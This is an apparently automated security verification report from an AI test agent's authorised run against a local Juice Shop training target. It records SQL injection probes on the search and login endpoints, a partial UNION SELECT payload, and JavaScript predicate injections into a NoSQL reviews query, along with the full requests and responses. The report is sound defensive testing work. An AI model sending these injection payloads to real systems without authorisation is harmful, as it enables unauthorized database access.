# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-21 18:26 UTC · AppSec Verifier 0.1.0a1 (cbb2cbb8, 2026-12-21) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-21 18:26 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 10/10 scheduled findings started (100%) · 10/13 runs including variants
- **Undecided** 2 insufficient evidence · 1 limit reached (by attempt)
- **Test agent** 70 model calls · 622.35s · $2.0978 at API prices
- **Technical QA** 4 model calls · 37.00s · $0.2608 at API prices
- **Presentation** 16 model calls · 200.01s · $1.1520 at API prices
- **Evidence QA** 8 model calls · 53.12s · $0.7425 at API prices

## Summary

🟥 **6 verified** · 🟥 1 verified without exploit · 🟨 3 undecided · 10 of 110 findings selected

**Confirmed by assessment severity** 3 critical · 3 high

**Shown without exploit by assessment severity** 1 high

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 2 | 2 | 2 | 0 | 0 | 0 | 0 |
| NoSQL injection | 4 | 4 | 1 | 0 | 3 | 0 | 0 |
| Code injection | 3 | 3 | 3 | 0 | 0 | 0 | 0 |
| Template injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### SQL injection · 2 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-007](#t-007) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (2 variants)** | [T-006](#t-006) · SQL injection in login authentication query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### NoSQL injection · 1 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-033](#t-033) · NoSQL $where injection in product review lookup and order tracking | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟨 Undecided | [T-034](#t-034) · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18 | 🟠 High | No proof: the test ran, but the selected observation reflects the test input. |
| 🟨 Undecided | [T-062](#t-062) · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟠 High | Limit reached: the test agent's steps for this finding; raise them with --max-attempts. |
| 🟨 Undecided | [T-081](#t-081) · NoSQL operator injection — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403). |

### Code injection · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-008](#t-008) · Server-side eval of user profile username — routes/userProfile.ts:65 | 🔴 Critical | Each control's freshly computed result appeared in its own answer. |
| 🟥 **Verified** | [T-050](#t-050) · Stored username evaluated with eval in profile page — routes/userProfile.ts:65 | **🟠 High → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |
| 🟥 Verified without exploit | [T-049](#t-049) · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23 | 🟠 High | Fresh unknown names in the declared input raised an evaluation error that names the language knows did not. |

### Template injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-035](#t-035) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Each control's freshly computed result appeared in its own answer. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-033](#t-033) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-050](#t-050) confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

## Tested findings

### SQL injection

<a id="t-007"></a>
#### 🟥 T-007 · SQL injection in product search query — routes/search.ts:23

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-007)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 18:27 UTC | [F-007](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-007) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 5, 11: no engine error; balanced '"', steps 7, 13: no engine error; balanced '`', steps 9, 15: no engine error; syntax break "'", steps 4, 10: engine error; syntax break '"', steps 6, 12: no engine error; syntax break '`', steps 8, 14: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **5** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **11** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 18 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 19 | `GET /rest/products/search?q=%27%29%29+UNION+SELECT+NULL%2C%2745c1c91fe07b%27%7C%7C%2724b4…` | anonymous | 500, 1078 bytes |
| 22 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| … | 3 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-007-22b38d0181804489-sql-injection-in-product-search-query-http-1.png](evidence/T-007-22b38d0181804489-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-007-22b38d0181804489-sql-injection-in-product-search-query-http-2.png](evidence/T-007-22b38d0181804489-sql-injection-in-product-search-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-007-22b38d0181804489-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 8, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; the excerpt of step 12, whose answer is withheld or not kept; the excerpt of step 13, whose answer is withheld.

```text
Test agent's account: Sending a single quote in the q parameter of GET /rest/products/search breaks the backend SQL query (HTTP 500 engine error), while a balanced pair of quotes does not, reproduced twice; other metacharacters (double-quote, backtick) caused no break, confirming the single quote is unsanitized and reaches the raw SQL LIKE clause built in routes/search.ts:23.
```

**Attack · step 4** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Sent q=apple' (breaks SQL string literal)
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Sent q=apple'' (balanced quotes, valid SQL string)
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Sent q=apple\" (unrelated metacharacter, no break)
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
Test agent: Sent q=apple\"\" balanced counterpart
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple"" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
Test agent: Sent q=apple` (unrelated metacharacter, no break)
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
Test agent: Sent q=apple`` balanced counterpart
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple`` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 10** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat: q=apple' breaks SQL again
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 11** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat balanced q=apple''
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 12** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Repeat q=apple\"
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 13** · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
Test agent: Repeat balanced q=apple\"\"
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple"" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 14** · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
Test agent: Repeat q=apple`
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 15** · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
Test agent: Repeat balanced q=apple``
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple`` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 18 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 1078 B · 500, 2019 B

the agent said: "The q parameter is concatenated unescaped into a LIKE clause, so closing the quote and appending a UNION SELECT with a marker column returns the marker in the JSON product list, proving SQL injection."

experiment check: the controls stopped at step 27, where control 'true #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-007-22b38d0181804489-exchanges.json`, `evidence/T-007-22b38d0181804489-poc.har`, `evidence/T-007-22b38d0181804489-sql-injection-in-product-search-query-http-1.png`, `evidence/T-007-22b38d0181804489-sql-injection-in-product-search-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-007](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-007) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/search.ts|CWE-89`

<a id="t-006"></a>
#### 🟥 T-006 · SQL injection in login authentication query — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-006)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 18:28 UTC | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png)

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-9195e456f4b3ceee-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 6, 8, 11, 12, 13, 14.

```text
Test agent's account: Posting an email value with a single unbalanced quote to /rest/user/login triggers a backend SQL error (HTTP 500), while the same value with the quote balanced, or with non-SQL delimiter characters (backtick, double-quote) in either balanced or unbalanced form, returns the ordinary 401 authentication failure. This confirms the email field is concatenated unescaped into the raw SQL query at routes…
```

**Attack · step 3** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unbalanced single quote in email breaks the SQL string literal, causing a backend engine error
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass-vrf09b7c6aa","email":"vrf09b7c6aa_nomatch@juice-sh.op'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced single quote (closed literal) restores valid SQL syntax, returning the ordinary auth failure
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass-vrf09b7c6aa","email":"vrf09b7c6aa_nomatch@juice-sh.op''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of the unbalanced single-quote break, same result
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass-vrf09b7c6aa","email":"vrf09b7c6aa_nomatch@juice-sh.op'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of the balanced single-quote control
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass-vrf09b7c6aa","email":"vrf09b7c6aa_nomatch@juice-sh.op''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Double-quote character (not the SQL delimiter) causes no error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass-vrf09b7c6aa","email":"vrf09b7c6aa_nomatch@juice-sh.op\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Backtick character (not the SQL delimiter) causes no error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass-vrf09b7c6aa","email":"vrf09b7c6aa_nomatch@juice-sh.op`"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass-vrf09b7c6aa","email":"⟦vrf09b7c6aa_nomatch@juice-sh.op\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass-vrf09b7c6aa","email":"⟦vrf09b7c6aa_nomatch@juice-sh.op``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass-vrf09b7c6aa","email":"⟦vrf09b7c6aa_nomatch@juice-sh.op\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass-vrf09b7c6aa","email":"⟦vrf09b7c6aa_nomatch@juice-sh.op``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass-vrf09b7c6aa","email":"⟦vrf09b7c6aa_nomatch@juice-sh.op\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass-vrf09b7c6aa","email":"⟦vrf09b7c6aa_nomatch@juice-sh.op`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-006-9195e456f4b3ceee-exchanges.json`, `evidence/T-006-9195e456f4b3ceee-poc.har`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### NoSQL injection

<a id="t-033"></a>
#### 🟥 T-033 · NoSQL $where injection in product review lookup and order tracking

**Verified** · confidence medium · **🟠 High → 🔴 Critical**

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-033)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-21 18:29 UTC | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 11, 16: 2 entries; true condition, steps 12, 14, 17, 19: 2 entries; false condition, steps 13, 15, 18, 20: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 4 | `GET /rest/products/1%7C%7Ctrue/reviews` | anonymous | 200, 5198 bytes |
| 5 | `GET /rest/products/1%7C%7Cfalse/reviews` | anonymous | 200, 395 bytes |
| 6 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 7 | `GET /rest/products/1%7C%7Ctrue/reviews` | anonymous | 200, 5198 bytes |
| 8 | `GET /rest/products/1%7C%7Cfalse/reviews` | anonymous | 200, 395 bytes |
| **11** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D556172%29/reviews` | anonymous | 200, 395 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D558799%29/reviews` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28558799%21%3D%3D556172%29/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28558799%21%3D%3D558799%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D556172%29/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D558799%29/reviews` | anonymous | 200, 30 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28558799%21%3D%3D556172%29/reviews` | anonymous | 200, 395 bytes |
| … | 1 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png)

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-2daf02f0b4f0df7b-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated request to GET /rest/products/:id/reviews with id containing a JavaScript boolean predicate controls the $where clause evaluated by MongoDB. True predicates appended with && leave the baseline review set unchanged; false predicates empty it, proving arbitrary JS predicate injection into the database query.
```

**Normal request · step 11** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request for product 1 reviews
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"jT23xxCyamgmeFSBZ","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"TQnDiW2MaZxyAAexA","liked":true}]}
```

**Attack · step 12** · `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D556172%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: id with true JS predicate appended
⟦1 && (556172===556172)⟧: injected true JS predicate in id
```

```http
GET /rest/products/⟦1 && (556172===556172)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"jT23xxCyamgmeFSBZ","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"TQnDiW2MaZxyAAexA","liked":true}]}
```

**Attack · step 13** · `GET /rest/products/1%20%26%26%20%28556172%3D%3D%3D558799%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: id with false JS predicate appended
⟦1 && (556172===558799)⟧: injected false JS predicate in id
⟦"data":[]⟧: empty result proves predicate controls query logic
```

```http
GET /rest/products/⟦1 && (556172===558799)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 14** · `GET /rest/products/1%20%26%26%20%28558799%21%3D%3D556172%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true predicate pair (negated form)
```

```http
GET /rest/products/1 && (558799!==556172)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"jT23xxCyamgmeFSBZ","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"TQnDiW2MaZxyAAexA","liked":true}]}
```

**Control · step 15** · `GET /rest/products/1%20%26%26%20%28558799%21%3D%3D558799%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate pair (negated form)
```

```http
GET /rest/products/1 && (558799!==558799)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

